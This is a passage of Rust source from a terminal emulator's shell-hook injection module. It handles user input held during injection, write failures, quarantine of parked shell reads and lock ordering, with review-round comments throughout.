    /// R15 (Astra 11): a failed write counts only what is KNOWN unsent (the
    /// piece's untaken rest and every later piece); a failed flush counts
    /// nothing of the piece (uncertain), only the pieces never written.
    fn deliver_delayed_locked(
        &self,
        id: Uuid,
        owner: &HeldOwner,
        acked: Option<&mut Option<(u64, Instant)>>,
        held: Vec<u8>,
        mut w: Option<&mut (dyn Write + Send)>,
        may_defer: bool,
    ) -> Option<Vec<u8>> {
        let ep = DiscardEp::Inject(owner.serial);
        let total = held.len();
        let mut rest: &[u8] = &held;
        let drop_rest = |rest: &[u8], why: &'static str| {
            #[cfg(test)]
            TEST_HELD_DISCARDED.lock().insert(id, rest.len());
            note_discard(id, rest, ep, why);
            ninfo!(
                "terminal {id}: {} byte(s) of input held during the hook injection DISCARDED ({why}) — no live acknowledgement from a shell still established in front; they are never typed into another shell",
                rest.len()
            );
        };
        let mut acked = acked;
        while !rest.is_empty() {
            let Some(mark) = acked.as_deref_mut() else {
                drop_rest(rest, reason::UNOWNED);
                return None;
            };
            let reached = self.ingest_reached(id, mark);
            if !self.held_owner(id, owner, Release::Acknowledged) {
                drop_rest(rest, reason::OWNER_LEFT);
                return None;
            }
            if let Err(since) = reached {
                if may_defer && since.elapsed() < RELEASE_DRAIN_MAX {
                    return Some(rest.to_vec());
                }
                drop_rest(rest, reason::UNOWNED);
                return None;
            }
            // R16 (Astra 1a HIGH): ONE submitted line per piece — a literal
            // CR/LF or a win32-input-mode Enter (`submission_end`); R15 cut
            // on CR/LF only, so a GUI's encoded Enters left several lines
            // in one piece.
            let n = submission_end(rest).unwrap_or(rest.len());
            let (piece, tail) = rest.split_at(n);
            let Some(w) = w.as_deref_mut() else {
                drop_rest(rest, reason::NO_WRITER);
                return None;
            };
            let wrote = write_counted(w, piece);
            if !wrote.ok() {
                // (`rest` is the piece and everything after it: what starts
                // past what the PTY took is known unsent; a failed flush
                // leaves the piece uncertain, and only the rest unsent.)
                let known = match wrote {
                    Wrote::Failed { .. } => wrote.unsent_keys(rest),
                    Wrote::All | Wrote::Unflushed => keys_from(rest, piece.len()),
                };
                note_discard_keys(id, known, ep, reason::WRITE_FAILED);
                nwarn!(
                    "terminal {id}: {} byte(s) of input held during the hook injection could NOT be delivered (the PTY write failed; {:?}) — {} byte(s) known unsent",
                    rest.len(),
                    wrote,
                    wrote.unsent(piece).len() + tail.len()
                );
                return None;
            }
            #[cfg(test)]
            super::testpoint::hit_for("held-piece-written", id);
            rest = tail;
        }
        if total > 0 {
            ninfo!("terminal {id}: {total} byte(s) of input held during the hook injection delivered — the injected shell acknowledged its payload");
        }
        None
    }

    /// TEST ONLY: terminal `id` has an armed injection holding `held`, its
    /// reader typed (the pump waits for its echo).
    #[cfg(test)]
    pub(super) fn test_injection_holding(&self, id: Uuid, depth: usize, held: &[u8]) {
        let now = Instant::now();
        let mut e = NestHook::new(depth, bootstrap::nested_injection("T1"), "sudo su", 0, now);
        e.token = "T1".into();
        // R11: the rigs are pwsh tabs with a typed `ssh u@h` in front — the
        // evidence is that hop's OWN ssh, running (a watch on this process,
        // which runs for the whole test). (R10 gave the spawn, which R11
        // no longer takes as evidence about a nested shell away from its
        // payload.)
        e.evidence = self.sessions.lock().get(&id).map_or(Evidence::Unknown, |s| {
            Evidence::Watched(s.gen, vec![std::sync::Arc::new(super::procinfo::ProcWatch::new(std::process::id()))])
        });
        e.phase = Phase::AwaitEcho { sent: now, last_len: 0, last_change: now, rtt: None };
        e.held = held.to_vec();
        self.nesthooks.lock().insert(id, e);
    }

    /// TEST ONLY: a GUARDED payload for the depth-1 shell carrying `T1` of
    /// spawn `gen` (episode `opener`, host `key`, transport evidence `ssh`),
    /// its reader typed, holding `held`.
    #[cfg(test)]
    pub(super) fn test_guarded_injection_holding(&self, id: Uuid, gen: u64, opener: &str, key: &str, ssh: Vec<std::sync::Arc<super::procinfo::ProcWatch>>, held: &[u8]) {
        let now = Instant::now();
        let mut e = NestHook::new(1, bootstrap::nested_injection_with("true"), opener, 0, now);
        e.guard = Some(PayloadGuard { gen, ssh, depth: 1, token: "T1".into(), opener: opener.into(), key: key.into() });
        e.phase = Phase::AwaitEcho { sent: now, last_len: 0, last_change: now, rtt: None };
        e.held = held.to_vec();
        self.nesthooks.lock().insert(id, e);
    }

    /// TEST ONLY (R10): terminal `id`'s injection in flight — its serial and
    /// what it holds.
    #[cfg(test)]
    pub(super) fn test_injection(&self, id: Uuid) -> Option<(u64, Vec<u8>)> {
        self.nesthooks.lock().get(&id).map(|e| (e.serial, e.held.clone()))
    }

    /// TEST ONLY (R10): terminal `id`'s injection in flight has reached its
    /// reads (the reader typed, the payload not yet) — as the pump leaves it.
    #[cfg(test)]
    pub(super) fn test_enter_reads(&self, id: Uuid) {
        let now = Instant::now();
        if let Some(e) = self.nesthooks.lock().get_mut(&id) {
            e.phase = Phase::AwaitEcho { sent: now, last_len: 0, last_change: now, rtt: None };
        }
    }

    /// TEST ONLY (R10): the transport evidence terminal `id`'s injection
    /// was armed with.
    #[cfg(test)]
    pub(super) fn test_injection_evidence(&self, id: Uuid) -> Option<Evidence> {
        self.nesthooks.lock().get(&id).map(|e| e.evidence.clone())
    }

    /// TEST ONLY (R10): replace terminal `id`'s injection in flight by a NEW
    /// one (another serial) for the same shell, holding `held` — what an arm
    /// racing a step decided for the old one leaves behind.
    #[cfg(test)]
    pub(super) fn test_replace_injection(&self, id: Uuid, held: &[u8]) -> u64 {
        let mut map = self.nesthooks.lock();
        let old = map.get(&id).cloned().expect("an injection to replace");
        let mut e = NestHook::new(old.depth, old.inj.clone(), &old.opener, 0, Instant::now());
        e.token = old.token.clone();
        e.evidence = old.evidence.clone();
        e.phase = old.phase;
        e.held = held.to_vec();
        let serial = e.serial;
        map.insert(id, e);
        serial
    }

    /// TEST ONLY: the production payload send (takes the writer, writes the
    /// payload, then the held input on the ownership verdict).
    #[cfg(test)]
    pub(super) fn test_send_payload(&self, id: Uuid) {
        self.send_nesthook_payload(id, None, "test");
    }

    /// Stop an injection, logged (only when one was in flight).
    pub(super) fn cancel_nesthook(&self, id: Uuid, why: &str) {
        self.remove_nesthook(id, Some(why));
    }

    /// Stop injection `serial` of terminal `id` (a step the pump decided
    /// for that entry): another injection armed since is left alone.
    fn cancel_nesthook_as(&self, id: Uuid, serial: u64, why: &str) {
        self.remove_nesthook_as(id, Some(serial), Some(why));
    }

    /// R10: the in-band upload `tok` ended — remove ITS step's injection,
    /// if one is in flight (silently), and never another one.
    ///
    /// R12 (Astra 5): a step whose reader was already typed is never just
    /// dropped — its shell is parked in the reads (`remove_nesthook_cond`
    /// gives them a neutral completion first).
    pub(super) fn remove_upload_step(&self, id: Uuid, tok: &str) {
        let serial = self.nesthooks.lock().get(&id).filter(|e| e.upload.as_ref().is_some_and(|(t, _)| t == tok)).map(|e| e.serial);
        if let Some(serial) = serial {
            self.remove_nesthook_as(id, Some(serial), None);
        }
    }

    /// R12 (Astra 5): upload `tok` ended, and its finisher holds terminal
    /// `id`'s writer (`w`): its step's injection goes NOW, in this writer
    /// hold and before anything held for the upload is written — compared
    /// by the upload's token and the entry's serial. A reader already typed
    /// gets its neutral completion (an empty payload) first: the user's
    /// bytes that follow can never be read as payload lines, and the shell
    /// is never left parked.
    ///
    /// Returns false when nothing more may be written after it (the
    /// finisher's terminator and held bytes included): the completion's
    /// write failed, or a reader of this terminal is quarantined already.
    /// R13 (Astra 9): the entry is removed only AFTER its completion
    /// succeeded — R12 removed it first, so a partial write left nothing
    /// to stop later writes into the reads; now it stays, quarantined.
    pub(super) fn complete_upload_step_locked(&self, id: Uuid, tok: &str, w: &mut (dyn Write + Send)) -> bool {
        let serial = {
            let map = self.nesthooks.lock();
            match map.get(&id) {
                Some(e) if matches!(e.phase, Phase::Quarantined) => return false,
                Some(e) if e.upload.as_ref().is_some_and(|(t, _)| t == tok) => e.serial,
                _ => return true,
            }
        };
        !matches!(self.retire_entry_locked(id, serial, Some(w), &|| true), Retired::Quarantined)
    }

    /// R15 (Astra 2b): terminal `id` is being DELETED — marked in the
    /// nested-hook map's hold, FIRST thing in the deletion, before any of
    /// its input protection (a reattach hold, the injection) is removed.
    /// From here, input that captured its writer writes nothing (the
    /// router answers `Closed` in the same map hold that would find the
    /// entry gone), and no held input is owned (`held_owner`).
    pub(super) fn nesthook_mark_closing(&self, id: Uuid) {
        let _map = self.nesthooks.lock();
        CLOSING.lock().insert(id);
    }

    /// R13 (Astra 9): is a reader of terminal `id` quarantined (a write
    /// into it failed part-way — nothing may be written to the tty)?
    pub(super) fn nesthook_quarantined(&self, id: Uuid) -> bool {
        self.nesthooks.lock().get(&id).is_some_and(|e| matches!(e.phase, Phase::Quarantined))
    }

    /// Drop the injection entry, delivering anything it was holding for the
    /// user. `why` = Some logs the stop (unless the shell was already hooked:
    /// a hooked entry retiring with its world is not news); None is silent.
    ///
    /// Must never be called with the terminal's PTY writer held. An entry
    /// holding nothing is removed under the map lock alone; after that, any
    /// input sees no entry and is written directly, so nothing can be lost.
    /// One holding bytes is removed UNDER THE WRITER LOCK and its bytes are
    /// written before the lock is released, so input arriving meanwhile
    /// queues behind them instead of overtaking them.
    pub(super) fn remove_nesthook(&self, id: Uuid, why: Option<&str>) {
        self.remove_nesthook_as(id, None, why);
    }

    /// `remove_nesthook` of the entry `serial` only (None: whichever entry
    /// is in flight). R10: the entry is identified ONCE, and every later
    /// step — the removal after waiting for the writer included — acts on
    /// that entry only (R9 looked the id up again and could remove, and
    /// release the held bytes of, an injection armed meanwhile).
    pub(super) fn remove_nesthook_as(&self, id: Uuid, serial: Option<u64>, why: Option<&str>) {
        self.remove_nesthook_cond(id, serial, why, &|| true);
    }

    /// `remove_nesthook_as`, only while `pre` holds — judged in the SAME
    /// map hold as each removal decision (R12, Astra 5: an installer whose
    /// upload expired between its check and its supersede removed a
    /// successor). `pre` may read the upload table (a leaf under the map).
    /// Returns false when `pre` failed (nothing was removed).
    ///
    /// R12 (Astra 5): an entry whose reader is typed and whose payload is
    /// not (`AwaitEcho`) is retired under the writer, and its parked reads
    /// get a neutral completion before anything else is written. R13
    /// (Astra 9): it stays in the map until that completion succeeded; a
    /// failed one leaves it quarantined, and a quarantined entry is removed
    /// only once its endpoint is known closed. R13 (Neon 1 F5): its log,
    /// and a late payload's stand-down (which publishes a status), happen
    /// after the writer is released.
    fn remove_nesthook_cond(&self, id: Uuid, serial: Option<u64>, why: Option<&str>, pre: &dyn Fn() -> bool) -> bool {
        // (A caller that judged its precondition BEFORE this call would be
        // judging it here, before the hold.)
        #[cfg(test)]
        super::testpoint::hit_for("remove-judging", id);
        let target = {
            let map = self.nesthooks.lock();
            if !pre() {
                return false;
            }
            map.get(&id).filter(|e| serial.is_none_or(|s| e.serial == s)).map(|e| (e.serial, e.upload.as_ref().map(|(t, _)| t.clone())))
        };
        let Some((serial, upload)) = target else { return true };
        // An in-band upload step whose injection stood down will never
        // answer: end THAT upload now (its input hold must not last to the
        // timeout).
        if why.is_some() {
            if let Some(tok) = &upload {
                self.inband_injection_stopped_for(id, tok);
            }
        }
        {
            let mut map = self.nesthooks.lock();
            if !pre() {
                return false;
            }
            match map.get(&id) {
                Some(e) if e.serial != serial => return true,
                None => return true,
                Some(e) if e.held.is_empty() && !e.phase.parked() => {
                    let removed = map.remove(&id);
                    drop(map);
                    #[cfg(test)]
                    super::testpoint::hit_for("remove-fast", id);
                    if let Some(e) = removed {
                        self.after_removal(id, &e, why);
                    }
                    return true;
                }
                Some(_) => {}
            }
        }
        let writer = self.sessions.lock().get(&id).map(|s| s.writer.clone());
        #[cfg(test)]
        super::testpoint::hit_for("remove-writer", id);
        // (Taken BEFORE the writer: dropped after it.)
        let defer = LogDefer::new();
        let mut guard = writer.as_ref().map(|w| w.lock());
        // R10: the entry identified above, and only it (one armed while this
        // waited for the writer is another injection's).
        let out = match guard.as_mut() {
            Some(w) => self.retire_entry_locked(id, serial, Some(&mut ***w), pre),
            None => self.retire_entry_locked(id, serial, None, pre),
        };
        drop(guard);
        drop(defer);
        match out {
            Retired::PreFailed => return false,
            Retired::Removed(e) => self.after_removal(id, &e, why),
            Retired::Gone | Retired::Quarantined => {}
        }
        self.flush_undelivered_notice(id);
        true
    }

    /// What follows a removal, with NO writer and no map held: the stop's
    /// log, and a late payload's stand-down.
    fn after_removal(&self, id: Uuid, e: &NestHook, why: Option<&str>) {
        let Some(why) = why else { return };
        if !matches!(e.phase, Phase::Hooked) {
            ninfo!("terminal {id}: nested hook injection stopped at depth {} — {why}", e.depth);
        }
        if e.guard.is_some() {
            self.persist_payload_stopped(id);
        }
    }

    /// R13 (Astra 9): retire entry `serial` of terminal `id`, under its
    /// writer (`w`; None: no session — nothing can be written, and no
    /// reader is left to complete). `pre` is judged in the map hold that
    /// decides.
    ///
    /// A reader that may be parked in its reads, at an endpoint still open,
    /// gets its NEUTRAL completion (four tagged lines with an empty body:
    /// the reads return, nothing runs) while the entry is STILL in the map;
    /// the entry is removed only once that write succeeded. A failed or
    /// partial write quarantines it instead. A quarantined entry stays
    /// until its endpoint is known closed. A removed entry's held input
    /// goes where the ownership verdict says, or is discarded (and said).
    fn retire_entry_locked(&self, id: Uuid, serial: u64, mut w: Option<&mut (dyn Write + Send)>, pre: &dyn Fn() -> bool) -> Retired {
        let (phase, owner) = {
            let map = self.nesthooks.lock();
            if !pre() {
                return Retired::PreFailed;
            }
            match map.get(&id).filter(|e| e.serial == serial) {
                Some(e) => (e.phase, HeldOwner::of(e)),
                None => return Retired::Gone,
            }
        };
        if phase.parked() {
            if let Some(w) = w.as_deref_mut() {
                if self.endpoint_open(id, &owner) {
                    if matches!(phase, Phase::Quarantined) {
                        return Retired::Quarantined;
                    }
                    let lines = bootstrap::nested_injection_with("").payload_lines();
                    let ok = lines.iter().all(|l| write_line(w, l));
                    #[cfg(test)]
                    super::testpoint::hit_for("neutral-completion", id);
                    if !ok {
                        self.quarantine(id, serial, "its empty payload");
                        return Retired::Quarantined;
                    }
                    ninfo!("terminal {id}: the injection's typed reader got an empty payload — its shell is not left parked in the reads");
                }
            }
        }
        let removed = {
            let mut map = self.nesthooks.lock();
            if map.get(&id).is_some_and(|e| e.serial == serial) {
                map.remove(&id)
            } else {
                None
            }
        };
        let Some(e) = removed else { return Retired::Gone };
        self.release_removed_locked(id, &e, w);
        Retired::Removed(Box::new(e))
    }

    /// R13 (Astra 9): a write into entry `serial`'s typed reader (`what`)
    /// failed part-way: the entry stays, quarantined — whatever it held is
    /// discarded (and said), and nothing more is written to the reader.
    /// Called under the writer.
    fn quarantine(&self, id: Uuid, serial: u64, what: &str) {
        let held = {
            let mut map = self.nesthooks.lock();
            match map.get_mut(&id).filter(|e| e.serial == serial) {
                Some(e) => {
                    e.phase = Phase::Quarantined;
                    e.waiting = AckWait::No;
                    // R16: the bound starts at the FIRST failure.
                    e.quarantined_at.get_or_insert_with(Instant::now);
                    Some(std::mem::take(&mut e.held))
                }
                None => None,
            }
        };
        let Some(held) = held else { return };
        if !held.is_empty() {
            #[cfg(test)]
            TEST_HELD_DISCARDED.lock().insert(id, held.len());
            note_discard(id, &held, DiscardEp::Inject(serial), reason::QUARANTINED);
        }
        nwarn!(
            "terminal {id}: the PTY write of the injection's {what} failed part-way — its shell may still be parked in the reads; nothing more is written to it ({} held byte(s) discarded) until it is gone",
            held.len()
        );
    }

    /// The held input of a REMOVED entry, under the writer (`w`; None: no
    /// session). K5: what the user typed while the injection waited was
    /// typed FOR the injected shell. It is released only on the same
    /// verdict as every other release, decided here under the writer: that
    /// shell is still registered (a returning outer prompt retires it —
    /// both retirement paths remove the injection AFTER that), and for a
    /// guarded episode its transport is positively alive and the episode
    /// current. Otherwise it is discarded — never typed into whatever shell
    /// is in front now.
    ///
    /// R14 (Astra 4a): input that waited for an ACKNOWLEDGED shell is
    /// delayed input — delivered piece by piece on the verdict taken at
    /// each write (`deliver_delayed_locked`; a removal cannot wait for the
    /// ingest: behind, it is discarded).
    fn release_removed_locked(&self, id: Uuid, e: &NestHook, w: Option<&mut (dyn Write + Send)>) {
        if e.held.is_empty() {
            return;
        }
        if e.ack.is_some() {
            let mut mark = e.drain_mark;
            self.deliver_delayed_locked(id, &HeldOwner::of(e), Some(&mut mark), e.held.clone(), w, false);
            return;
        }
        let ep = DiscardEp::Inject(e.serial);
        if !self.held_input_owned(id, e) {
            #[cfg(test)]
            TEST_HELD_DISCARDED.lock().insert(id, e.held.len());
            note_discard(id, &e.held, ep, reason::UNOWNED);
            ninfo!(
                "terminal {id}: {} byte(s) of input typed while the hook injection waited were DISCARDED — the shell they were typed for is gone (or its ownership is unknown); they are never typed into another shell",
                e.held.len()
            );
            return;
        }
        match w.map(|w| write_counted(w, &e.held)) {
            Some(Wrote::All) => ninfo!("terminal {id}: {} byte(s) of input held during the hook injection delivered", e.held.len()),
            // R15 (Astra 11): only what is known unsent is counted.
            Some(wrote) => {
                note_discard_keys(id, wrote.unsent_keys(&e.held), ep, reason::WRITE_FAILED);
                nwarn!(
                    "terminal {id}: {} byte(s) of input held during the hook injection could not be delivered (the PTY write failed; {wrote:?})",
                    e.held.len()
                );
            }
            None => {
                note_discard(id, &e.held, ep, reason::NO_WRITER);
                ninfo!(
                    "terminal {id}: {} byte(s) of input held during the hook injection could not be delivered — the session is gone",
                    e.held.len()
                );
            }
        }
    }

    /// R12 (Astra 5): is the shell an entry was for still at the other end
    /// of the tty — registered in front at its depth with its token, the
    /// nested world open, its spawn the same and its transport not known to
    /// have ended? (Where a parked reader's neutral completion may go: four
    /// `:` no-op lines in any POSIX shell.) Called under the writer.
    fn endpoint_open(&self, id: Uuid, o: &HeldOwner) -> bool {
        if o.token.is_empty() || o.depth == 0 || closing(id) {
            return false;
        }
        let in_front = self.blocks.lock().get(&id).is_some_and(|s| {
            let (_, nested) = s.tokens();
            nested.len() == o.depth && nested.get(o.depth - 1).is_some_and(|t| *t == o.token)
        });
        if !in_front || !self.nested_open.lock().contains(&id) {
            return false;
        }
        let gen_now = self.sessions.lock().get(&id).map(|s| s.gen);
        match &o.guard {
            Some(g) => gen_now == Some(g.gen) && super::persist::transport_alive(&g.ssh),
            None => match &o.evidence {
                Evidence::Spawn(g) => gen_now == Some(*g),
                Evidence::Watched(g, w) => gen_now == Some(*g) && super::persist::transport_alive(w),
                Evidence::Unknown => gen_now.is_some(),
            },
        }
    }

    /// THE way user (and controller) input reaches a terminal: `C2D::Input`,
    /// a composer `SubmitCommand` and `ctl send`/`key`/`run` all come through
    /// here.
    ///
    /// Everything that decides where input goes, and everything Pulse types
    /// on its own, is serialized on the terminal's PTY writer lock. Before,
    /// the notifications ran first and the write came after, unlocked, while
    /// the pump typed on its own thread — so between "the injection is not
    /// typing yet" and the user's write, the pump could type the reader line,
    /// and the user's line landed between the reader and its payload, where
    /// the reader's `read`s took it as payload (the H2 shape). The same gap
    /// let a chain step be typed onto a half-typed line. Under the lock, input
    /// either lands entirely before Pulse's line (and the injection sees it)
    /// or entirely after the payload.
    pub(super) fn write_user_input(
        &self,
        id: Uuid,
        bytes: &[u8],
        why: &str,
    ) -> std::io::Result<Delivery> {
        let submitted = bytes.last().is_some_and(|b| *b == b'\r' || *b == b'\n');
        // remote-completion: flushes its own payload ahead of these bytes if
        // a query is parked in `__tc_cq`. It writes, so it runs BEFORE the
        // writer is taken (the lock is not re-entrant).
        self.comp_on_input(id);
        let Some(writer) = self.sessions.lock().get(&id).map(|s| s.writer.clone()) else {
            // No session: the notifications still apply (a dead terminal's
            // chain must not type into its successor's first line).
            self.cancel_reestablish(id, why);
            // remote-persistence: typing while the link is down (the
            // reconnect wait) is the user driving too — the reconnect's
            // fresh shell must not get the chain typed after it.
            super::persist::note_typed_while_down(id);
            return Ok(Delivery::NoSession);
        };
        // R15 (Astra, writer table): a cold journal is opened HERE, before
        // the writer — the router under it reads an open journal only.
        self.warm_journal(id);
        #[cfg(test)]
        super::testpoint::hit_for("input-writer", id);
        // R13: lines logged under the writer are written after it (taken
        // BEFORE the writer: dropped after it).
        let defer = LogDefer::new();
        let mut w = writer.lock();
        // R16 (Astra 1c): a terminal being deleted takes no input — asked
        // under the writer, BEFORE the reattach hold below (R15 asked only
        // in the router, which this hold returns ahead of: the bytes were
        // held for a runtime the deletion is retiring, and `Held` said).
        // (The router asks again, in the map hold that finds the entry.)
        if closing(id) {
            drop(w);
            drop(defer);
            ninfo!("terminal {id}: input for a terminal being deleted was not written");
            return Ok(Delivery::NoSession);
        }
        // F2: the user typing takes the shell back — any in-flight chain
        // re-establish stops, under the lock its typing takes too.
        self.cancel_reestablish(id, why);
        // remote-persistence: keystrokes typed while a reattach's image and
        // re-delivered hooks are still arriving wait until they are in —
        // under this same lock, so they can never interleave with them.
        if self.persist_hold_locked(id, bytes) {
            return Ok(Delivery::Held);
        }
        let routed = self.nesthook_route_locked(id, bytes, submitted, &mut **w);
        if matches!(routed, Routed::Closed) {
            drop(w);
            drop(defer);
            ninfo!("terminal {id}: input for a terminal being deleted was not written");
            return Ok(Delivery::NoSession);
        }
        if matches!(routed, Routed::Held) {
            drop(w);
            drop(defer);
            // R12: a discard decided under the writer is said after it.
            // R13 (Neon 1 F5): and a late payload's stand-down runs there.
            self.flush_undelivered_notice(id);
            return Ok(Delivery::Held);
        }
        if matches!(routed, Routed::Caller) {
            let wrote = w.write_all(bytes).and_then(|_| w.flush());
            drop(w);
            drop(defer);
            self.flush_undelivered_notice(id);
            wrote?;
        } else {
            drop(w);
            drop(defer);
            self.flush_undelivered_notice(id);
        }
        if submitted || super::persist::win32_enter_down(bytes) {
            // remote-persistence Phase 2 (consented hosts only): a typed
            // ssh's hook injection that stood down for a password prompt
            // gets another go once the user has answered it.
            self.typed_after_submit(id);
        }
        Ok(Delivery::Written)
    }

    /// R14 (Astra 4c): a COMPETING release of held bytes (a reattach
    /// window's, `persist_release_window`) — under the writer `w` — is
    /// admitted by the injection exactly as typed input is: with a reader
    /// exposed in its reads, or a wait for an acknowledgement open, the
    /// bytes join the injection's hold (released on its verdict, or
    /// discarded and said); with a quarantined reader they are discarded
    /// and said. True: the injection took them (the caller writes nothing);
    /// false: no injection stands in the way — the caller writes them.
    /// R13 checked the quarantine only, and wrote straight through a
    /// reader parked in its reads.
    pub(super) fn nesthook_admit_locked(&self, id: Uuid, bytes: &[u8], w: &mut (dyn Write + Send)) -> bool {
        let submitted = bytes.last().is_some_and(|b| *b == b'\r' || *b == b'\n');
        !matches!(self.nesthook_route_locked(id, bytes, submitted, w), Routed::Caller)
    }

    /// The injection's half of `write_user_input`, called with the writer
    /// held: where the bytes went (or that the caller writes them now).
    fn nesthook_route_locked(
        &self,
        id: Uuid,
        bytes: &[u8],
        submitted: bool,
        w: &mut (dyn Write + Send),
    ) -> Routed {
        let now = Instant::now();
        // Read before the map lock (the journal lock is its own leaf): the
        // length at the moment of a submit is what the answer must exceed.
        // R15 (Astra, writer table): of a journal ALREADY open only — a
        // cold open (`Journal::open`, the sidecar rehydrate) never runs
        // under the writer; `write_user_input` warms it before taking it.
        let len = self.journal_len_open(id);
        let mut late_abandoned: Option<Option<String>> = None;
        // R10: an overflow is judged for THIS entry and on THIS owner, both
        // captured under the same lock that decided the route (R9 looked
        // the entry up again later: removed meanwhile, its chunk went raw).
        let mut overflow: Option<(u64, HeldOwner)> = None;
        let mut discarded: Option<(Vec<u8>, usize, &'static str, u64)> = None;
        let first_hold: bool;
        let route = {
            let mut map = self.nesthooks.lock();
            // R15 (Astra 2b): judged in the SAME map hold as the entry: the
            // deletion marks the terminal closing BEFORE it removes the
            // entry, so input that finds the entry gone because of it finds
            // the mark (and writes nothing).
            if closing(id) {
                return Routed::Closed;
            }
            let Some(e) = map.get_mut(&id) else {
                return Routed::Caller;
            };
            first_hold = e.held.is_empty() && e.waiting == AckWait::No;
            // R15 (Astra 2a): the reason of a discard is the wait's (an
            // overflow, or evidence that can never release it).
            let why = match (e.phase, e.waiting) {
                (Phase::Quarantined, _) => reason::QUARANTINED,
                (_, AckWait::Discard) => e.discard_why,
                _ => reason::OVERFLOW,
            };
            let route = e.route_input(bytes, submitted, len, now);
            if route == InputRoute::DiscardHeld {
                let mut gone = std::mem::take(&mut e.held);
                gone.extend_from_slice(bytes);
                // R16 (Astra 13): counted on the wait's own decoder — its
                // chunks are one contiguous stream, so a sequence cut
                // between two of them is one keystroke, and a win32
                // down/up pair (whichever chunk its key-up lands in) one.
                let keys = count_keys(&gone, &mut e.discard_dec);
                discarded = Some((gone, keys, why, e.serial));
            }
            match route {
                InputRoute::DeliverAbandon => {
                    late_abandoned = map.remove(&id).filter(|e| e.guard.is_some()).map(|e| e.upload.map(|(t, _)| t));
                }
                InputRoute::FlushThenDeliver => overflow = Some((e.serial, HeldOwner::of(e))),
                _ => {}
            }
            route
        };
        // R13 (Astra lock table): what is said about the route is logged
        // with the map released (and, under the writer, at its release).
        if let Some((gone, keys, why, serial)) = &discarded {
            note_discard_keys(id, *keys, DiscardEp::Inject(*serial), why);
            if *why == reason::QUARANTINED {
                ninfo!("terminal {id}: {} byte(s) typed while a reader of the injection may still be parked in its reads (a write into it failed) — DISCARDED", gone.len());
            } else if *why == reason::UNOWNED {
                ninfo!(
                    "terminal {id}: {} byte(s) typed before the injected shell acknowledged its payload — DISCARDED (no evidence could ever release them to it)",
                    gone.len()
                );
            } else {
                ninfo!(
                    "terminal {id}: {} byte(s) typed while the injected shell's acknowledgement was awaited — DISCARDED with the hold they outgrew (no evidence to write them on)",
                    gone.len()
                );
            }
        }
        match route {
            InputRoute::DeliverAbandon => ninfo!("terminal {id}: nested hook injection stopped — the user is typing at the nested prompt"),
            InputRoute::Hold if first_hold => ninfo!(
                "terminal {id}: input arrived while the shell is parked in the hook \
                 injection's reads — held until the payload is out"
            ),
            _ => {}
        }
        if let Some(upload) = late_abandoned {
            // A late payload (promotion / upload step) will never be typed:
            // its upload ends now (in this writer hold, as before); its
            // pending promotion's stand-down and status line (a broadcast)
            // run once the writer is released (R13, Neon 1 F5).
            let removed = self.inband_abandoned_locked(id, upload.as_deref());
            after_writer(id, AfterWriter::Abandoned { removed });
        }
        #[cfg(test)]
        if overflow.is_some() {
            super::testpoint::hit_for("overflow-routed", id);
        }
        match (route, overflow) {
            (InputRoute::Hold | InputRoute::DiscardHeld, _) => Routed::Held,
            (InputRoute::FlushThenDeliver, Some((serial, owner))) => {
                // N2/R10: the chunk that overflowed the hold is the same
                // user's input for the same shell: it and the held bytes are
                // ONE delivery, decided once, after the payload's (blocking)
                // writes — on the owner captured with the route.
                let (_, fate) = self.write_nesthook_payload_as(
                    id,
                    Some(serial),
                    w,
                    "the input held during the injection outgrew the hold",
                    Some((&owner, bytes)),
                );
                if fate == ChunkFate::Written {
                    Routed::Written
                } else {
                    #[cfg(test)]
                    TEST_OVERFLOW_DISCARDED.lock().insert(id, bytes.len());
                    // R14 (Astra 14): counted once — here only when the
                    // payload write did not already count it.
                    if fate == ChunkFate::Untouched {
                        note_discard(id, bytes, DiscardEp::Inject(serial), reason::UNOWNED);
                    }
                    ninfo!(
                        "terminal {id}: {} byte(s) that overflowed the injection's hold DISCARDED with it — the shell they were typed for is not established in front",
                        bytes.len()
                    );
                    Routed::Held
                }
            }
            _ => Routed::Caller,
        }
    }

    /// A typed reattach restored the held session's depth-`depth` shell
    /// (`persist_on_attach`): the episode is hooked, so the re-establish
    /// engine's parked resume unblocks. R13 (Astra 8): this is NOT an
    /// acknowledgement of any injection's payload — it carries no token and
    /// no live read — so nothing waiting for one is released by it (the
    /// pump discards it). Silent: its caller holds `persist`.
    pub(super) fn nesthook_on_init(&self, id: Uuid, depth: usize) {
        let marked = {
            let mut map = self.nesthooks.lock();
            match map.get_mut(&id) {
                // R14 (Astra 4c): never over an EXPOSED reader (typed, its
                // payload not all in, or quarantined): `Hooked` would read
                // as "nothing parked", and a removal would take it without
                // the writer.
                Some(e) if e.depth == depth && !e.phase.parked() && !matches!(e.phase, Phase::Hooked) => {
                    e.phase = Phase::Hooked;
                    true
                }
                _ => false,
            }
        };
        if marked {
            self.nested_reached(id);
        }
    }

    /// nested-death reinstate: the far side was REACHED. Only now is this
    /// episode's death a dropped link rather than a failed command — and
    /// any replay ladder this terminal was climbing has succeeded, so the
    /// next death starts again at the first rung instead of inheriting an
    /// hours-old backoff. True when a ladder was reset.
    fn nested_reached(&self, id: Uuid) -> bool {
        if let Some(l) = self.nested_life.lock().get_mut(&id) {
            l.established = true;
        }
        self.nested_retry.lock().remove(&id).is_some()
    }

    /// R13 (Astra 8): a nested-scope `init` read by the hook ingest — the
    /// hook's own `token`, the spawn `gen` it was read from, and whether
    /// it arrived inside a reattach's re-delivery window (`replaying`: the
    /// session's past, not the shell speaking now).
    pub(super) fn nesthook_init_ack(&self, id: Uuid, depth: usize, token: &str, gen: Option<u64>, replaying: bool) {
        self.nesthook_acknowledged(id, Some(depth), token, gen, !replaying, Ack::Hooks);
    }

    /// R13 (Opus A R12-1): an `hnote` read live from spawn `gen` of
    /// terminal `id`. True when it is the nested reader's "no hooks here"
    /// note (`{"kind":"nohook",…}`, Section A): consumed here, whether or
    /// not it acknowledges the injection in flight.
    pub(super) fn nesthook_nohook_note(&self, id: Uuid, gen: u64, token: &str, json: &[u8]) -> bool {
        let kind = serde_json::from_slice::<serde_json::Value>(json)
            .ok()
            .and_then(|v| v.get("kind").and_then(|k| k.as_str()).map(str::to_string));
        if kind.as_deref() != Some(NOHOOK_KIND) {
            return false;
        }
        let live = !self.persist_replaying(id);
        self.nesthook_acknowledged(id, None, token, Some(gen), live, Ack::NoHooks);
        true
    }

    /// R13 (Astra 8): the injected shell acknowledged — `kind` — and the
    /// acknowledgement counts only when it is EXACT and LIVE:
    ///   * it carries this injection's own token (the one only its payload
    ///     delivered: a fresh token per hook injection; a late payload's
